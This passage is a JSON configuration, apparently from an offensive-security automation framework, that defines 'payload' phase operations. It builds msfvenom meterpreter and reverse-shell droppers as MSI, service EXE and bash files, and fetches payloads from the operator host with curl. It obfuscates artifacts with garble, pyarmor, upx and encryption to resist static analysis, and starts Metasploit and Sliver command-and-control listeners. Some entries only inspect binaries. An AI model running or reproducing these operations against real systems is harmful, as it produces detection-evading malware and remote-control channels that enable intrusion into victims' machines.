      "operations": [
        {
          "name": "MSI Dropper",
          "label": "MSI Dropper",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_dropper_packaging_msi_dropper_msfvenom.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "msfvenom",
          "args": [
            "-p",
            "windows/x64/meterpreter/reverse_tcp",
            "LHOST={lhost}",
            "LPORT={lport}",
            "-f",
            "msi",
            "-o",
            "{artifacts}/dropper.msi"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Service EXE",
          "label": "Service EXE",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_dropper_packaging_service_exe_msfvenom.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "msfvenom",
          "args": [
            "-p",
            "windows/x64/shell_reverse_tcp",
            "LHOST={lhost}",
            "LPORT={lport}",
            "-f",
            "exe-service",
            "-o",
            "{artifacts}/svc.exe"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Shell Dropper",
          "label": "Shell Dropper",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_dropper_packaging_shell_dropper_msfvenom.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "msfvenom",
          "args": [
            "-p",
            "cmd/unix/reverse_bash",
            "LHOST={lhost}",
            "LPORT={lport}",
            "-f",
            "raw",
            "-o",
            "{artifacts}/dropper.sh"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Onefile Build",
          "label": "Onefile Build",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_dropper_packaging_onefile_build_pyinstaller.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "pyinstaller",
          "args": [
            "--onefile",
            "--noconsole",
            "{payload}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Script Compile",
          "label": "Script Compile",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_dropper_packaging_script_compile_shc.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "shc",
          "args": [
            "-f",
            "{payload}",
            "-o",
            "{artifacts}/dropper_compiled"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "SFX Archive",
          "label": "SFX Archive",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_dropper_packaging_sfx_archive_7z.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "7z",
          "args": [
            "a",
            "-sfx",
            "{artifacts}/dropper_sfx.exe",
            "{payload}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Zipped Dropper",
          "label": "Zipped Dropper",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_dropper_packaging_zipped_dropper_zip.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "zip",
          "args": [
            "-P",
            "infected",
            "dropper.zip",
            "{payload}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Encoded Dropper",
          "label": "Encoded Dropper",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_dropper_packaging_encoded_dropper_base64.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "base64",
          "args": [
            "-w0",
            "{payload}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Windows Encoded Drop",
          "label": "Windows Encoded Drop",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_dropper_packaging_windows_encoded_drop_curl.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "curl",
          "args": [
            "--max-time",
            "30",
            "-sS",
            "-o",
            "{artifacts}/payload.exe",
            "http://{lhost}:{lport}/payload.exe"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Cradle Render Check",
          "label": "Cradle Render Check",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_dropper_packaging_cradle_render_check_curl.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "curl",
          "args": [
            "--max-time",
            "30",
            "-sk",
            "http://{lhost}:{lport}/dropper.ps1"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Dropper Verify",
          "label": "Dropper Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_dropper_packaging_dropper_verify_file.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "file",
          "args": [
            "{payload}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Dropper Hash",
          "label": "Dropper Hash",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_dropper_packaging_dropper_hash_sha256sum.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "sha256sum",
          "args": [
            "{payload}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        }
      ]
    },
    {
      "id": "payload.artifact-obfuscation",
      "phase": "payload",
      "label": "ARTIFACT OBFUSCATION",
      "summary": "Obfuscate compiled artifacts to resist static analysis",
      "risk": "R1",
      "noise": "silent",
      "mitre": [
        "T1588.001",
        "T1587.001"
      ],
      "platforms": [
        "linux",
        "android",
        "windows"
      ],
      "privileges": [
        "none"
      ],
      "network": true,
      "parser": "lines",
      "timeout": 600,
      "opsec_safe": true,
      "schema": 3,
      "requires_artifacts": [],
      "provides": [
        "artifact:payload"
      ],
      "inputs": [
        {
          "key": "payload",
          "type": "file",
          "required": true
        }
      ],
      "operations": [
        {
          "name": "Go Obfuscate",
          "label": "Go Obfuscate",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_artifact_obfuscation_go_obfuscate_garble.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "garble",
          "args": [
            "-literals",
            "-tiny",
            "build",
            "-o",
            "{artifacts}/obfuscated.exe",
            "{payload}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Python Obfuscate",
          "label": "Python Obfuscate",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_artifact_obfuscation_python_obfuscate_pyarmor.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "pyarmor",
          "args": [
            "gen",
            "--output",
            "dist/",
            "{payload}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Pack Artifact",
          "label": "Pack Artifact",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_artifact_obfuscation_pack_artifact_upx.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "upx",
          "args": [
            "--best",
            "{payload}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Symbol Strip",
          "label": "Symbol Strip",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_artifact_obfuscation_symbol_strip_objcopy.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "objcopy",
          "args": [
            "--strip-all",
            "{payload}",
            "{artifacts}/stripped.bin"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Encrypt Artifact",
          "label": "Encrypt Artifact",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_artifact_obfuscation_encrypt_artifact_openssl.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "openssl",
          "args": [
            "enc",
            "-aes-256-cbc",
            "-salt",
            "-pbkdf2",
            "-in",
            "{payload}",
            "-out",
            "{artifacts}/artifact.enc",
            "-pass",
            "pass:tsec"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Encode Artifact",
          "label": "Encode Artifact",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_artifact_obfuscation_encode_artifact_base64.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "base64",
          "args": [
            "-w0",
            "{payload}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Hexdump Artifact",
          "label": "Hexdump Artifact",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_artifact_obfuscation_hexdump_artifact_xxd.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "xxd",
          "args": [
            "-p",
            "{payload}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Pre Obfuscation Strings",
          "label": "Pre Obfuscation Strings",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_artifact_obfuscation_pre_obfuscation_strings_strings.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "strings",
          "args": [
            "-n",
            "8",
            "{payload}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Post Obfuscation Scan",
          "label": "Post Obfuscation Scan",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_artifact_obfuscation_post_obfuscation_scan_yara.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "yara",
          "args": [
            "-r",
            "{asset:yara/tsec-payloads.yar}",
            "{payload}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Artifact Verify",
          "label": "Artifact Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_artifact_obfuscation_artifact_verify_file.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "file",
          "args": [
            "{payload}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Pre Hash",
          "label": "Pre Hash",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_artifact_obfuscation_pre_hash_sha256sum.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "sha256sum",
          "args": [
            "{payload}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Post Hash",
          "label": "Post Hash",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_artifact_obfuscation_post_hash_b2sum.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "b2sum",
          "args": [
            "{artifacts}/stripped.bin"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        }
      ]
    },
    {
      "id": "payload.binary-analysis",
      "phase": "payload",
      "label": "BINARY ANALYSIS",
      "summary": "Inspect compiled artifacts: format, imports, strings and traces",
      "risk": "R1",
      "noise": "silent",
      "mitre": [
        "T1588.001",
        "T1587.001"
      ],
      "platforms": [
        "linux",
        "android",
        "windows"
      ],
      "privileges": [
        "none"
      ],
      "network": true,
      "parser": "lines",
      "timeout": 600,
      "opsec_safe": true,
      "schema": 3,
      "requires_artifacts": [],
      "provides": [
        "artifact:payload"
      ],
      "inputs": [
        {
          "key": "binary",
          "type": "file",
          "required": true
        }
      ],
      "operations": [
        {
          "name": "Type Identify",
          "label": "Type Identify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_binary_analysis_type_identify_file.txt",
          "inputs": [
            {
              "key": "binary",
              "type": "text",
              "required": false,
              "default": "",
              "help": "binary"
            }
          ],
          "runner": "script",
          "binary": "file",
          "args": [
            "{binary}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "String Extract",
          "label": "String Extract",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_binary_analysis_string_extract_strings.txt",
          "inputs": [
            {
              "key": "binary",
              "type": "text",
              "required": false,
              "default": "",
              "help": "binary"
            }
          ],
          "runner": "script",
          "binary": "strings",
          "args": [
            "-n",
            "8",
            "{binary}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Disassemble",
          "label": "Disassemble",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_binary_analysis_disassemble_objdump.txt",
          "inputs": [
            {
              "key": "binary",
              "type": "text",
              "required": false,
              "default": "",
              "help": "binary"
            }
          ],
          "runner": "script",
          "binary": "objdump",
          "args": [
            "-d",
            "-M",
            "intel",
            "{binary}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Headers Dump",
          "label": "Headers Dump",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_binary_analysis_headers_dump_objdump.txt",
          "inputs": [
            {
              "key": "binary",
              "type": "text",
              "required": false,
              "default": "",
              "help": "binary"
            }
          ],
          "runner": "script",
          "binary": "objdump",
          "args": [
            "-x",
            "{binary}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "ELF Headers",
          "label": "ELF Headers",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_binary_analysis_elf_headers_readelf.txt",
          "inputs": [
            {
              "key": "binary",
              "type": "text",
              "required": false,
              "default": "",
              "help": "binary"
            }
          ],
          "runner": "script",
          "binary": "readelf",
          "args": [
            "-h",
            "{binary}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Section Dump",
          "label": "Section Dump",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_binary_analysis_section_dump_readelf.txt",
          "inputs": [
            {
              "key": "binary",
              "type": "text",
              "required": false,
              "default": "",
              "help": "binary"
            }
          ],
          "runner": "script",
          "binary": "readelf",
          "args": [
            "-S",
            "{binary}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Dynamic Info",
          "label": "Dynamic Info",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_binary_analysis_dynamic_info_readelf.txt",
          "inputs": [
            {
              "key": "binary",
              "type": "text",
              "required": false,
              "default": "",
              "help": "binary"
            }
          ],
          "runner": "script",
          "binary": "readelf",
          "args": [
            "-d",
            "{binary}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Symbol Table",
          "label": "Symbol Table",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_binary_analysis_symbol_table_nm.txt",
          "inputs": [
            {
              "key": "binary",
              "type": "text",
              "required": false,
              "default": "",
              "help": "binary"
            }
          ],
          "runner": "script",
          "binary": "nm",
          "args": [
            "-D",
            "{binary}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Library Trace",
          "label": "Library Trace",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_binary_analysis_library_trace_ltrace.txt",
          "inputs": [
            {
              "key": "binary",
              "type": "text",
              "required": false,
              "default": "",
              "help": "binary"
            }
          ],
          "runner": "script",
          "binary": "ltrace",
          "args": [
            "-o",
            "{artifacts}/ltrace_out.txt",
            "{binary}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Syscall Trace",
          "label": "Syscall Trace",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_binary_analysis_syscall_trace_strace.txt",
          "inputs": [
            {
              "key": "binary",
              "type": "text",
              "required": false,
              "default": "",
              "help": "binary"
            }
          ],
          "runner": "script",
          "binary": "strace",
          "args": [
            "-f",
            "-o",
            "{artifacts}/trace.txt",
            "{binary}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Hardening Check",
          "label": "Hardening Check",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_binary_analysis_hardening_check_checksec.txt",
          "inputs": [
            {
              "key": "binary",
              "type": "text",
              "required": false,
              "default": "",
              "help": "binary"
            }
          ],
          "runner": "script",
          "binary": "checksec",
          "args": [
            "file",
            "{binary}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Radare Imports",
          "label": "Radare Imports",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_binary_analysis_radare_imports_rabin2.txt",
          "inputs": [
            {
              "key": "binary",
              "type": "text",
              "required": false,
              "default": "",
              "help": "binary"
            }
          ],
          "runner": "script",
          "binary": "rabin2",
          "args": [
            "-i",
            "{binary}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        }
      ]
    },
    {
      "id": "payload.c2-configuration",
      "phase": "payload",
      "label": "C2 CONFIGURATION",
      "summary": "Configure listeners and handlers for implant callbacks",
      "risk": "R1",
      "noise": "silent",
      "mitre": [
        "T1588.001",
        "T1587.001"
      ],
      "platforms": [
        "linux",
        "android",
        "windows"
      ],
      "privileges": [
        "none"
      ],
      "network": true,
      "parser": "lines",
      "timeout": 600,
      "opsec_safe": true,
      "schema": 3,
      "requires_artifacts": [],
      "provides": [
        "artifact:payload"
      ],
      "inputs": [
        {
          "key": "lhost",
          "type": "target",
          "required": true
        },
        {
          "key": "lport",
          "type": "port",
          "required": true
        }
      ],
      "operations": [
        {
          "name": "TCP Handler",
          "label": "TCP Handler",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_c2_configuration_tcp_handler_msfconsole.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "msfconsole",
          "args": [
            "-q",
            "-x",
            "use exploit/multi/handler",
            "-x",
            "set PAYLOAD windows/x64/meterpreter/reverse_tcp",
            "-x",
            "set LHOST {lhost}",
            "-x",
            "set LPORT {lport}",
            "-x",
            "set ExitOnSession false",
            "-x",
            "exploit -j"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "HTTPS Handler",
          "label": "HTTPS Handler",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_c2_configuration_https_handler_msfconsole.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "msfconsole",
          "args": [
            "-q",
            "-x",
            "use exploit/multi/handler",
            "-x",
            "set PAYLOAD windows/x64/meterpreter/reverse_https",
            "-x",
            "set LHOST {lhost}",
            "-x",
            "set LPORT {lport}",
            "-x",
            "set ExitOnSession false",
            "-x",
            "exploit -j"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "MTLS Listener",
          "label": "MTLS Listener",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_c2_configuration_mtls_listener_sliver.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "sliver",
          "args": [
            "mtls",
            "--lhost",
            "{lhost}",
            "--lport",
            "{lport}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "HTTPS Listener",
          "label": "HTTPS Listener",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_c2_configuration_https_listener_sliver.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "sliver",
          "args": [
            "https",
            "--lhost",
            "{lhost}",
            "--lport",
            "{lport}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "DNS Listener",
          "label": "DNS Listener",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_c2_configuration_dns_listener_sliver.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "sliver",
          "args": [
            "dns",
            "--lport",
            "{lport}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
